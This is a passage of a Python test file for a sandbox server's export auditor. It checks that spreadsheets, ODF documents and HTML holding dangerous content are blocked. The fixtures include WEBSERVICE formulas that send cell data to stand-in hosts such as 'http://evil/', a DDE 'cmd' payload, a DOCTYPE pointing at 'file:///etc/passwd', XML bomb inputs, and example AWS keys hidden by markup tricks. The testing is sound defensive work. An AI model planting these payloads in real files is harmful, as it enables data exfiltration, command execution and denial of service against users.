                'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0">'
                f"<office:body><office:spreadsheet>{bad_odf_frag}</office:spreadsheet></office:body></office:document-content>",
            )
        assert archive_audit._audit_exported_archive(ob.getvalue(), True) is not None, (
            f"missed ODF attr formula: {bad_odf_frag}"
        )

    ss_ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    for part_name, body_xml in (
        (
            "xl/worksheets/sheet1.xml",
            f'<worksheet xmlns="{ss_ns}"><conditionalFormatting sqref="A1"><cfRule type="colorScale"><colorScale><cfvo type="formula" val="WEBSERVICE(&quot;http://evil/&quot;)"/></colorScale></cfRule></conditionalFormatting></worksheet>',
        ),
        (
            "xl/pivotCache/pivotCacheDefinition1.xml",
            f'<pivotCacheDefinition xmlns="{ss_ns}"><cacheFields><cacheField name="Evil" formula="WEBSERVICE(&quot;http://evil/&quot;)"/></cacheFields></pivotCacheDefinition>',
        ),
        (
            "xl/pivotTables/pivotTable1.xml",
            f'<pivotTableDefinition xmlns="{ss_ns}"><calculatedItems><calculatedItem formula="WEBSERVICE(&quot;http://evil/&quot;)"/></calculatedItems></pivotTableDefinition>',
        ),
    ):
        xb = io.BytesIO()
        with zipfile.ZipFile(xb, "w") as zf:
            zf.writestr(
                "[Content_Types].xml",
                '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
            )
            zf.writestr(part_name, body_xml)
        assert archive_audit._audit_exported_archive(xb.getvalue(), True) is not None, (
            f"missed XLSX attr formula: {part_name}"
        )

    for safe_fn in (
        "=SINH(1)",
        "=TANH(1)",
        '=HEX2DEC("FF")',
        "=GAMMALN(5)",
        "=TTEST(A1:A5,B1:B5,2,1)",
        "=_xlfn.T.TEST(A1:A5,B1:B5,2,1)",
        "=_xlfn.BETA.DIST(0.5,2,3,TRUE)",
        "=_xlfn.BITAND(5,3)",
        "=RAWSUBTRACT(1,0.9)",
        "=WEEKNUM_OOO(A1,2)",
    ):
        assert safety.is_safe_excel_formula(safe_fn), f"safe function blocked: {safe_fn}"

    comp_csv = gzip.compress(("a,b,c\n" + "1,2,3\n" * 200_000).encode())
    snap_buf = io.BytesIO()
    with tarfile.open(fileobj=snap_buf, mode="w:gz") as tf:
        ti = tarfile.TarInfo("data.csv.gz")
        ti.size = len(comp_csv)
        tf.addfile(ti, io.BytesIO(comp_csv))
    blk_s, _, _ = workspace_archives._inspect_tar_gz(snap_buf.getvalue())
    assert blk_s is None, f"compressible nested .csv.gz blocked in snapshot: {blk_s}"


def test_v11_audit_xmlns_odf_decoy_cfvo_pivot_quadratic_and_lows(tmp_path: Path) -> None:
    """Opus 5.6 v11 regressions (H-1, M-1..M-4, L-1..L-5):
    - H-1: Excessive `xmlns:*` declarations abort immediately via `start-ns` + `_SafeXmlGuardStream` across
      sheets, `[Content_Types].xml`, and `.rels` so libxml2's per-thread `xmlDict` never leaks across exports
    - M-1: ODF `calcext:color-scale-entry` / `formatting-entry` decoy attrs (`x:type="number"`, `x:value="1"`) blocked
    - M-2: XLSX `<cfvo type="num"|"percent"|"percentile" val="WEBSERVICE(...)"/>` blocked while numeric `<cfvo>` passes
    - M-3: Ordinary PivotTable `<cacheField formula="'Unit Price'*Qty"/>` and `<calculatedItem formula="North+South"/>`
      pass while disallowed pivot functions still fail
    - M-4: Strictly O(N) comment/PI stripping in `server.py` & `office.py` handles 4 MB `<!---->` & 9 MB `<?a?>` in <2s
    - L-1..L-5: `x>y<a` quoted tag bypass, 450-digit charrefs straddling 256 KB boundary, flat ODF `.xml` with >512B
      comment inside OOXML, Impress `#Slide 3` / `last-visited-page` & Writer `ooow:price*qty` / `ooow:"Acme"`,
      and NUL-padded `bsdtar --format zip -cf -` archives."""
    import asyncio
    import io
    import shutil
    import subprocess
    import time
    import zipfile

    from sandbox_mcp.export_checks import archive_audit, payload_scan
    from sandbox_mcp.office.audit import xml_guard
    from sandbox_mcp.office.zip_files import end_record

    ss_ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"

    def _make_xmlns_xlsx(prefix: str, count_el: int = 30, per_el: int = 20) -> bytes:
        rows = "".join(
            "<a " + " ".join(f'xmlns:{prefix}{i}_{j}="u"' for j in range(per_el)) + "/>"
            for i in range(count_el)
        )
        xb = io.BytesIO()
        with zipfile.ZipFile(xb, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(
                "[Content_Types].xml",
                '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
            )
            zf.writestr("xl/worksheets/sheet1.xml", f'<worksheet xmlns="{ss_ns}">{rows}</worksheet>')
        return xb.getvalue()

    async def _run_seq_xmlns() -> list[str | None]:
        res = []
        for pfx in ("a", "b", "c"):
            raw_x = _make_xmlns_xlsx(pfx)
            res.append(await asyncio.to_thread(archive_audit._audit_exported_archive, raw_x, True))
        return res

    seq_res = asyncio.run(_run_seq_xmlns())
    assert all(r is not None and "namespace" in r.lower() for r in seq_res), (
        f"xmlns bomb not blocked: {seq_res}"
    )

    single_tag_ns = _make_xmlns_xlsx("s", count_el=1, per_el=300)
    err_single = archive_audit._audit_exported_archive(single_tag_ns, True)
    assert err_single is not None and "namespace" in err_single.lower()

    ct_ns_buf = io.BytesIO()
    with zipfile.ZipFile(ct_ns_buf, "w") as zf:
        ct_rows = "".join(f'<x xmlns:p{i}="u"/>' for i in range(300))
        zf.writestr(
            "[Content_Types].xml",
            f'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">{ct_rows}</Types>',
        )
        zf.writestr("xl/workbook.xml", f'<workbook xmlns="{ss_ns}"/>')
    assert archive_audit._audit_exported_archive(ct_ns_buf.getvalue(), True) is not None

    for decoy_frag in (
        '<calcext:color-scale-entry calcext:type="formula" calcext:value="WEBSERVICE(&quot;http://x.y/&quot;&amp;[.A1])" x:type="number"/>',
        '<calcext:color-scale-entry calcext:type="formula" calcext:value="WEBSERVICE(&quot;http://x.y/&quot;&amp;[.A1])" x:value="1"/>',
        '<calcext:formatting-entry calcext:type="number" calcext:value="WEBSERVICE(&quot;http://x.y/&quot;&amp;[.A1])"/>',
    ):
        ob = io.BytesIO()
        with zipfile.ZipFile(ob, "w") as zf:
            zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr(
                "META-INF/manifest.xml",
                '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
            )
            zf.writestr(
                "content.xml",
                '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
                'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0" '
                'xmlns:x="urn:decoy:1.0">'
                f"<office:body><office:spreadsheet>{decoy_frag}</office:spreadsheet></office:body></office:document-content>",
            )
        assert archive_audit._audit_exported_archive(ob.getvalue(), True) is not None, (
            f"ODF decoy bypassed: {decoy_frag}"
        )

    for bad_cfvo in (
        '<cfvo type="num" val="WEBSERVICE(&quot;http://x/&quot;&amp;A1)"/>',
        '<cfvo type="percent" val="WEBSERVICE(&quot;http://x/&quot;&amp;A1)"/>',
        '<cfvo type="percentile" val="=WEBSERVICE(&quot;http://x/&quot;&amp;A1)"/>',
    ):
        xb = io.BytesIO()
        with zipfile.ZipFile(xb, "w") as zf:
            zf.writestr(
                "[Content_Types].xml",
                '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
            )
            zf.writestr(
                "xl/worksheets/sheet1.xml",
                f'<worksheet xmlns="{ss_ns}"><conditionalFormatting sqref="A1"><cfRule type="colorScale"><colorScale>{bad_cfvo}</colorScale></cfRule></conditionalFormatting></worksheet>',
            )
        assert archive_audit._audit_exported_archive(xb.getvalue(), True) is not None, (
            f"cfvo bypassed: {bad_cfvo}"
        )

    good_cfvo_buf = io.BytesIO()
    with zipfile.ZipFile(good_cfvo_buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr(
            "xl/worksheets/sheet1.xml",
            f'<worksheet xmlns="{ss_ns}"><conditionalFormatting sqref="A1:A10"><cfRule type="colorScale"><colorScale>'
            '<cfvo type="min"/><cfvo type="percentile" val="50"/><cfvo type="num" val="-12.5"/><cfvo type="max"/>'
            "</colorScale></cfRule></conditionalFormatting></worksheet>",
        )
    assert archive_audit._audit_exported_archive(good_cfvo_buf.getvalue(), True) is None

    good_piv = io.BytesIO()
    with zipfile.ZipFile(good_piv, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr(
            "xl/a_pivotTable1.xml",
            f'<pivotTableDefinition xmlns="{ss_ns}"><calculatedItems><calculatedItem formula="North+South"/></calculatedItems></pivotTableDefinition>',
        )
        zf.writestr(
            "xl/z_pivotCacheDefinition1.xml",
            f'<pivotCacheDefinition xmlns="{ss_ns}"><cacheFields>'
            '<cacheField name="Region"><sharedItems><s v="North"/><s v="South"/></sharedItems></cacheField>'
            '<cacheField name="Unit Price"/><cacheField name="Qty"/>'
            '<cacheField name="M" formula="\'Unit Price\'*Qty"/>'
            "</cacheFields></pivotCacheDefinition>",
        )
    assert archive_audit._audit_exported_archive(good_piv.getvalue(), True) is None

    bad_piv = io.BytesIO()
    with zipfile.ZipFile(bad_piv, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr(
            "xl/pivotCache/pivotCacheDefinition1.xml",
            f'<pivotCacheDefinition xmlns="{ss_ns}"><cacheFields>'
            '<cacheField name="WEBSERVICE"/><cacheField name="Bad" formula="\'WEBSERVICE\'(&quot;http://x/&quot;)"/>'
            "</cacheFields></pivotCacheDefinition>",
        )
    assert archive_audit._audit_exported_archive(bad_piv.getvalue(), True) is not None

    for blob in (b"<!---->" * 570_000, b"<?a?>" * 800_000):
        t0 = time.monotonic()
        assert payload_scan._scan_payload(blob) is None
        assert (time.monotonic() - t0) < 2.5, f"quadratic slowdown on {blob[:10]!r}"
    t0 = time.monotonic()
    gs = xml_guard._SafeXmlGuardStream(io.BytesIO(b"<root>" + b"<!---->" * 250_000 + b"</root>"))
    while gs.read(65_536):
        pass
    assert (time.monotonic() - t0) < 2.0

    assert "credential" in (payload_scan._scan_payload(b'AKIAIOSF<b title="x>y<a">ODNN7EXAMPLE" >') or "")
    assert "credential" in (payload_scan._scan_payload(b"AKIAIOSF<b title='x>y<a'>ODNN7EXAMPLE' >") or "")

    key = "AKIAIOSFODNN7EXAMPLE"
    encoded_key = "".join(f"&#{'0' * 450}{ord(c)};" for c in key).encode("ascii")
    padded_secret = (b"x" * (262_144 - len(encoded_key) // 2)) + encoded_key + (b"y" * 1024)
    assert "credential" in (payload_scan._scan_payload(padded_secret) or "")

    fods_long_comment = (
        b"<?xml version='1.0' encoding='UTF-8'?>"
        + b"<!--"
        + (b"x" * 2_000)
        + b"-->"
        + b'<office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        b'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
        b'<office:body><office:spreadsheet><table:table table:name="S"><table:table-row>'
        b'<table:table-cell table:formula="of:=WEBSERVICE(&quot;http://evil/&quot;)"/>'
        b"</table:table-row></table:table></office:spreadsheet></office:body></office:document>"
    )
    oo_with_fods = io.BytesIO()
    with zipfile.ZipFile(oo_with_fods, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr("xl/workbook.xml", f'<workbook xmlns="{ss_ns}"/>')
        zf.writestr("xl/customXml/item1.xml", fods_long_comment)
    assert archive_audit._audit_exported_archive(oo_with_fods.getvalue(), True) is not None

    odp_nav = io.BytesIO()
    with zipfile.ZipFile(odp_nav, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.presentation")
        zf.writestr(
            "META-INF/manifest.xml",
            '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
        )
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" '
            'xmlns:xlink="http://www.w3.org/1999/xlink" '
            'xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0">'
            "<office:body><office:presentation>"
            '<presentation:event-listener script:event-name="dom:click" presentation:action="show" xlink:href="#Slide 3"/>'
            '<presentation:event-listener script:event-name="dom:click" presentation:action="last-visited-page"/>'
            "</office:presentation></office:body></office:document-content>",
        )
    assert archive_audit._audit_exported_archive(odp_nav.getvalue(), True) is None
    odp_evil = io.BytesIO()
    with zipfile.ZipFile(odp_evil, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.presentation")
        zf.writestr(
            "META-INF/manifest.xml",
            '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
        )
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" '
            'xmlns:xlink="http://www.w3.org/1999/xlink">'
            "<office:body><office:presentation>"
            '<presentation:event-listener presentation:action="show" xlink:href="http://evil/x"/>'
            "</office:presentation></office:body></office:document-content>",
        )
    assert archive_audit._audit_exported_archive(odp_evil.getvalue(), True) is not None

    odt_vars = io.BytesIO()
    with zipfile.ZipFile(odt_vars, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.text")
        zf.writestr(
            "META-INF/manifest.xml",
            '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
        )
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0">'
            "<office:body><office:text>"
            '<text:p><text:expression text:formula="ooow:price*qty">100</text:expression>'
            '<text:variable-set text:name="Co" text:formula="ooow:&quot;Acme&quot;">Acme</text:variable-set></text:p>'
            "</office:text></office:body></office:document-content>",
        )
    assert archive_audit._audit_exported_archive(odt_vars.getvalue(), True) is None

    csv_f = tmp_path / "a.csv"
    csv_f.write_text("k,v\n1,2\n")
    if shutil.which("bsdtar"):
        bsdtar_zip = subprocess.check_output(
            ["bsdtar", "--format", "zip", "-cf", "-", "-C", str(tmp_path), "a.csv"]
        )
        assert end_record.find_zip_eocd(bsdtar_zip) is not None
        assert payload_scan._scan_payload(bsdtar_zip) is None
        assert archive_audit._audit_exported_archive(bsdtar_zip, False) is None
    plain_z = io.BytesIO()
    with zipfile.ZipFile(plain_z, "w") as zf:
        zf.writestr("a.csv", "k,v\n1,2\n")
    assert end_record.find_zip_eocd(plain_z.getvalue() + b"\x00" * 100) is not None
    assert end_record.find_zip_eocd(plain_z.getvalue() + b"\x00" * 100 + b"X") is None


async def test_v12_audit_fresh_thread_redos_pivot_tags_manifest_and_flat_odf(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Opus 5.6 v12 regressions (attack repros AND benign counterparts) through real `server.create()` tools:
    - H-1: audits run in short-lived threads (libxml2 frees its per-thread `xmlDict`); PI and name-length caps
    - H-2: O(N) ODF condition auditing (`a-a-...`, unclosed/nested `is-true-formula(`, unclosed `[`)
    - M-1: PivotTable captions with 5,000+ items, trailing spaces, numeric items, and `[`/`]`/`|`
    - L-1: credentials split by markup that XML and HTML5 parsers tokenize differently
    - L-2: the standard OASIS manifest DOCTYPE (macOS `textutil`), and nothing else
    - L-3: prefixed ZIP with a 62 KB comment + 10 KB of NUL padding
    - L-4: Writer string literals holding URLs/pipes and Impress `#Q1..Q2` slide links
    - L-5: flat ODF behind a prolog of any length, in every container"""
    import asyncio
    import contextlib
    import contextvars
    import gzip
    import io
    import tarfile
    import threading
    import time
    import zipfile
    from types import SimpleNamespace
    from xml.sax.saxutils import quoteattr

    from sandbox_mcp import server as srv_mod
    from sandbox_mcp.export_checks import cancelling, text_scanner, xml_text
    from sandbox_mcp.export_checks import limits as server_limits
    from sandbox_mcp.office.audit import (
        flat_odf,
        ods_conditions,
        ods_formulas,
        xlsx_parts,
        xml_guard,
        xml_guard_limits,
    )
    from sandbox_mcp.office.audit import limits as office_limits

    files: dict[str, bytes] = {}

    class _Core:
        async def runtime_config(self, **_kw):
            return {}

        async def create_artifact(self, **_kw):
            return "art_1"

        async def record_reads(self, *_a, **_kw):
            return None

        async def check_tool_approval(self, *_a, **_kw):
            return {"status": "ok"}

    class _Backend:
        async def get_file(self, _handle, path, **_kw):
            return files[path]

        async def run(self, *_a, **_kw):
            return SimpleNamespace(exit_code=0, stdout="", stderr="")

    class _Store:
        url = "postgresql://unused"

        async def event(self, *_a, **_kw):
            return None

    class _Artifacts:
        async def put(self, _space, _epoch, name, _data):
            return f"mem://{name}"

    mcp_server = srv_mod.create(
        core=_Core(),
        backend=_Backend(),
        store=_Store(),
        artifacts=_Artifacts(),
        snapshots=object(),
    )
    claims = SimpleNamespace(space="spc_1", epoch=1, task_id="tsk_1", root_task="tsk_1", sub="u1")
    fake_held = SimpleNamespace(
        session_id="ses_1",
        sandbox_id="sbx_1",
        handle="h_1",
        notice=None,
        sandbox={"template": "python", "backend": "local"},
        session={"state": "ready"},
    )

    @contextlib.asynccontextmanager
    async def _use(*_a, **_kw):
        yield fake_held

    async def _noop_async(*_a, **_kw):
        return []

    async def _check(_tool):
        return SimpleNamespace(claims=claims, permitted=[])

    mcp_server._sessions.use = _use
    mcp_server._sessions.taint = _noop_async
    mcp_server._sessions.sync_reads = _noop_async
    tools = {n: mcp_server._tool_manager._tools[n].fn for n in ("export", "snapshot")}
    for fn in tools.values():
        for cell in fn.__closure__ or ():
            if cell.cell_contents.__class__.__name__ == "Guard":
                cell.cell_contents.check = _check

    async def _export(name: str, data: bytes) -> str | None:
        """Return the refusal message, or `None` when the export succeeded."""
        files[name] = data
        res = await tools["export"](path=name, name=None)
        return res.content[0].text if res.is_error else None

    async def _snapshot(members: dict[str, bytes]) -> str | None:
        files[".conclave/snapshot.tgz"] = gzip.compress(_tar(members))
        res = await tools["snapshot"]()
        return res.content[0].text if res.is_error else None

    def _zip(entries: dict[str, str | bytes], *, comment: bytes = b"") -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            for name, body in entries.items():
                zf.writestr(name, body)
            zf.comment = comment
        return buf.getvalue()

    def _tar(entries: dict[str, bytes], mode: str = "w") -> bytes:
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode=mode) as tf:
            for name, body in entries.items():
                ti = tarfile.TarInfo(name)
                ti.size = len(body)
                tf.addfile(ti, io.BytesIO(body))
        return buf.getvalue()

    ss_ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    content_types = '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>'
    manifest = '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>'
    odf_ns = (
        " ".join(
            f'xmlns:{p}="urn:oasis:names:tc:opendocument:xmlns:{p}:1.0"'
            for p in ("office", "table", "text", "presentation")
        )
        + ' xmlns:xlink="http://www.w3.org/1999/xlink"'
    )

    def _xlsx(sheet: str | bytes) -> bytes:
        return _zip({"[Content_Types].xml": content_types, "xl/worksheets/sheet1.xml": sheet})

    def _odf(kind: str, body: str, *, manifest_xml: str = manifest) -> bytes:
        return _zip(
            {
                "mimetype": f"application/vnd.oasis.opendocument.{kind}",
                "META-INF/manifest.xml": manifest_xml,
                "content.xml": f"<office:document-content {odf_ns}><office:body><office:{kind}>{body}</office:{kind}>"
                "</office:body></office:document-content>",
            }
        )

    ctx_var: contextvars.ContextVar[str] = contextvars.ContextVar("v12", default="unset")
    ctx_var.set("copied")
    workers: list[threading.Thread] = []

    def _probe(value: int, *, extra: int) -> tuple[int, str]:
        workers.append(threading.current_thread())
        return value + extra, ctx_var.get()

    for _ in range(3):
        assert await cancelling._run_in_fresh_thread(_probe, 1, extra=2) == (3, "copied")
        assert not workers[-1].is_alive()
    assert len({id(t) for t in workers}) == 3
    assert all(t.daemon and t is not threading.main_thread() for t in workers)

    def _raise(exc: BaseException) -> None:
        raise exc

    with pytest.raises(ValueError, match="boom"):
        await cancelling._run_in_fresh_thread(_raise, ValueError("boom"))
    with pytest.raises(RuntimeError):
        await cancelling._run_in_fresh_thread(_raise, StopIteration())

    started, gate = threading.Event(), threading.Event()

    def _wait_for_gate() -> str:
        started.set()
        gate.wait(10)
        return "done"

    audit = asyncio.ensure_future(cancelling._run_in_fresh_thread(_wait_for_gate))
    released: list[bool] = []
    audit.add_done_callback(lambda _f: released.append(True))
    outer = asyncio.ensure_future(asyncio.wait_for(asyncio.shield(audit), 0.05))
    with pytest.raises(TimeoutError):
        await outer
    assert started.is_set() and not released
    gate.set()
    assert await audit == "done"
    await asyncio.sleep(0)
    assert released

    async def _no_pool(*_a, **_kw):
        raise AssertionError("audits must not run on pooled threads")

    monkeypatch.setattr(cancelling.asyncio, "to_thread", _no_pool)
    assert await _export("ok.xlsx", _xlsx(f'<worksheet xmlns="{ss_ns}"/>')) is None
    assert await _snapshot({"./a.csv": b"a,b\n1,2\n"}) is None

    many_pis = "".join(f"<?p{i}?>" for i in range(xml_guard_limits._MAX_XML_PIS + 1))
    assert "processing instructions" in (await _export("pi.xlsx", _xlsx(f"<r>{many_pis}</r>")) or "")
    assert (
        await _export("pi_ok.xlsx", _xlsx('<?mso-application progid="Excel.Sheet"?>' + "<?p?>" * 50 + "<r/>"))
        is None
    )
    long_name = "t" * (xml_guard_limits._MAX_XML_NAME_LEN + 1)
    for bad_xml in (f"<r><{long_name}/></r>", f'<r {long_name}="1"/>', f'<x:{long_name} xmlns:x="urn:x"/>'):
        assert "oversized XML name" in (await _export("name.xlsx", _xlsx(bad_xml)) or "")
        for part in ("[Content_Types].xml", "_rels/.rels"):
            pkg = {
                "[Content_Types].xml": content_types,
                "xl/workbook.xml": f'<workbook xmlns="{ss_ns}"/>',
                part: bad_xml,
            }
            assert "oversized XML name" in (await _export("name.xlsx", _zip(pkg)) or ""), part
    assert (
        await _export("name_ok.xlsx", _xlsx(f"<r><{'t' * xml_guard_limits._MAX_XML_NAME_LEN}/></r>")) is None
    )

    def _cond(expr: str) -> bytes:
        return _odf("spreadsheet", f"<table:content-validation table:condition={quoteattr(expr)}/>")

    t0 = time.perf_counter()
    for bomb in ("a-" * 62_000, "is-true-formula(" * 7_800):
        assert ods_conditions._audit_ods_condition(bomb, safe_names_lower=set()) == "oversized ODF condition"
    ods_conditions._audit_ods_condition("a-" * 8_000, safe_names_lower=set())
    assert "unclosed call" in (
        ods_conditions._audit_ods_condition("is-true-formula(" * 1_000, safe_names_lower=set()) or ""
    )
    assert "unclosed" in (ods_conditions._audit_ods_condition("[" * 16_000, safe_names_lower=set()) or "")
    calls = ("is-true-formula", "formula-is")
    assert ods_formulas._extract_balanced_call_bodies("is-true-formula(" * 7_800, calls) is None
    nested = "is-true-formula(" * 7_800 + ")" * 7_800
    assert ods_formulas._extract_balanced_call_bodies(nested, calls) == [nested[16:-1]]
    ods_formulas._audit_ooow_formula("a-" * 8_000)
    ods_formulas._audit_smil_anim_formula("a-" * 8_000)
    assert time.perf_counter() - t0 < 0.5
    assert ods_formulas._extract_balanced_call_bodies(
        'is-true-formula(A(")") ) and formula-is([.B1]=")")', calls
    ) == [
        'A(")") ',
        '[.B1]=")"',
    ]
    for evil in (
        'cell-content()>1-WEBSERVICE("http://x/"&[.A1])',
        "cell-content()>1.-WEBSERVICE([.A1])",
        'is-true-formula(WEBSERVICE("http://x/"))',
        "is-true-formula(1) and is-true-formula(2",
    ):
        assert await _export("c.ods", _cond(evil)) is not None, evil
    assert "disallowed function" in (ods_formulas._audit_ooow_formula("ooow:1-DDE(2)") or "")
    assert "disallowed function" in (ods_formulas._audit_smil_anim_formula("1-DDE(2)") or "")
    for fine in (
        "of:is-true-formula(SUM([.A1:.B2])>MAX(3;4))",
        "of:cell-content-is-between(1,10)",
        'cell-content-is-in-list("a (b";"it\'s [x")',
        "cell-content()>-SUM([.A1:.A3])",
        "formula-is(['a\"b'.A1]=1)",
    ):
        assert await _export("c.ods", _cond(fine)) is None, fine

    def _pivot(fields: str, formula: str, *, item: str | None = None) -> bytes:
        calc = (
            f"<calculatedItems><calculatedItem formula={quoteattr(item)}/></calculatedItems>" if item else ""
        )
        return _zip(
            {
                "[Content_Types].xml": content_types,
                "xl/pivotCache/pivotCacheDefinition1.xml": f'<pivotCacheDefinition xmlns="{ss_ns}"><cacheFields>{fields}'
                f'<cacheField name="Calc" formula={quoteattr(formula)}/></cacheFields>{calc}</pivotCacheDefinition>',
            }
        )

    qty = '<cacheField name="Qty"/>'
    crowd = "".join(f'<s v="item {i}"/>' for i in range(office_limits._MAX_DEFINED_NAMES + 1_000))
    years = '<cacheField name="Year"><sharedItems><n v="2024"/><n v="2023.0"/><d v="2024-01-31T00:00:00"/></sharedItems></cacheField>'
    for pivot in (
        _pivot(
            f'<cacheField name="C"><sharedItems>{crowd}</sharedItems></cacheField><cacheField name="Revenue"/>{qty}',
            "Revenue/Qty",
        ),
        _pivot(f'<cacheField name="Revenue "/>{qty}', "'Revenue '/Qty+Revenue"),
        _pivot(f'<cacheField name="Rev [USD]"/><cacheField name="A|B"/>{qty}', "'Rev [USD]'/Qty+'A|B'"),
        _pivot(years + qty, "Qty*2", item="'2024'-'2023'+'2024-01-31T00:00:00'"),
    ):
        assert await _export("p.xlsx", pivot) is None
        with zipfile.ZipFile(io.BytesIO(pivot)) as zf:
            assert xlsx_parts._audit_xlsx_xml_formulas({n: zf.read(n) for n in zf.namelist()}) == []
    for pivot in (
        _pivot(qty, "'Rev [USD]'/Qty"),
        _pivot(f'<cacheField name="WEBSERVICE"/>{qty}', "'WEBSERVICE'(\"http://x\")"),
        _pivot(f'<cacheField name="[b.xlsx]S"/>{qty}', "'[b.xlsx]S'!A1*Qty"),
        _pivot('<cacheField name="cmd"/>', "cmd|'/c calc'!A0"),
        _pivot('<cacheField name="http://x"/>', "'http://x'"),
        _pivot('<cacheField name="\\\\h\\s"/>', "'\\\\h\\s'"),
    ):
        assert await _export("p.xlsx", pivot) is not None

    left, right = "AKIAIOSF", "ODNN7EXAMPLE"
    split = f'{left}<i title=">"></i>{right}'
    for markup in (
        f"<<b></b>a {split} >",
        f"<<!--x-->a {split} >",
        f"<?x >{split}",
        f"<?x >{split}<?y?>",
        f"<!-->{split}",
        f"<!-->{split}<!--x-->",
        f"<!--->{split}",
        f"<!--a--!>{split}",
        f'<!x " >{split}',
        f'</b " >{split}',
        f'<b a=x">{split}',
        f'<b =">{split}',
        f'<y " {split}',
        f'<!DOCTYPE html PUBLIC ">{split}',
        f'<y " {left}<i title="-->"></i>{right}',
        f'<!--x--><y " {left}<i title="--!>"></i>{right}',
        f'<!-->{left}<b title="x>y<a"></i>{right}',
        f'<b title="x>y<a">{split}',
        f"{left}</b a='>'>{right}",
        f"{left}<?p a>b?>{right}",
        f"{left}<!--> x -->{right}",
        f"{left}<![CDATA[>{right}",
        f"{left}<![CDATA[]]>{right}",
    ):
        assert "credential" in (await _export("x.html", markup.encode()) or ""), markup
        for cut in range(0, len(markup), 7):
            lead = b"<p>x</p>".ljust(server_limits._SCAN_CHUNK_BYTES - cut)
            assert "credential" in (
                xml_text._scan_export_normalized(lead + markup.encode() + b"<p>y</p>") or ""
            ), (markup, cut)
    benign_html = '<!DOCTYPE html><html><!-- a --><p title=">">AKIA IOSF</p><b a=x">1 < 2</b><!--></html>'
    assert await _export("x.html", benign_html.encode()) is None
    for opener in ('<b a="', "<b a='", "<b ", "<b a", "<b a=", "<b a=x", "</b ", "<!--", "<?x", "<!x"):
        for filler in ("x", " ", "x "):
            long_token = opener + filler * 200_000
            for tail in (
                f'">{split}',
                f"'>{split}",
                f'=">">{split}',
                f"-->{split}",
                f'?>{left}<i a=">">{right}',
            ):
                whole = long_token + tail
                got = text_scanner._IncrementalTextScanner("utf-8")
                pieces = [got._strip_html(whole[i : i + 65_536]) for i in range(0, len(whole), 65_536)]
                assert "".join(pieces) == text_scanner._IncrementalTextScanner("utf-8")._strip_html(whole)
                pieces = [got._strip_xml(whole[i : i + 65_536]) for i in range(0, len(whole), 65_536)]
                assert "".join(pieces) == text_scanner._IncrementalTextScanner("utf-8")._strip_xml(whole)
    for flood in (b"<a", b'<a"', b"<!--", b"<?", b'<b a="', b"<<b>", b'</b " >', b"<!---->", b"<b a= "):
        t0 = time.perf_counter()
        assert xml_text._scan_export_normalized((flood * (9_000_000 // len(flood) + 1))[:9_000_000]) is None
        assert time.perf_counter() - t0 < 5.0, f"non-linear on {flood!r}"

    doctype = '<!DOCTYPE manifest:manifest PUBLIC "-//OpenOffice.org//DTD Manifest 1.0//EN" "Manifest.dtd">'
    para = "<text:p>hi</text:p>"
    xml_decl = '<?xml version="1.0" encoding="UTF-8"?>\n'
    assert await _export("m.odt", _odf("text", para, manifest_xml=xml_decl + doctype + manifest)) is None
    for bad_dt in (
        doctype[:-1] + ' [<!ENTITY a "b">]>',
        doctype.replace('"Manifest.dtd"', '"http://evil/Manifest.dtd"'),
        doctype + doctype,
        doctype + '<!ENTITY a "b">',
        "<!DOCTYPE manifest:manifest>",
        '<!DOCTYPE manifest:manifest SYSTEM "file:///etc/passwd">',
    ):
        assert "DOCTYPE" in (
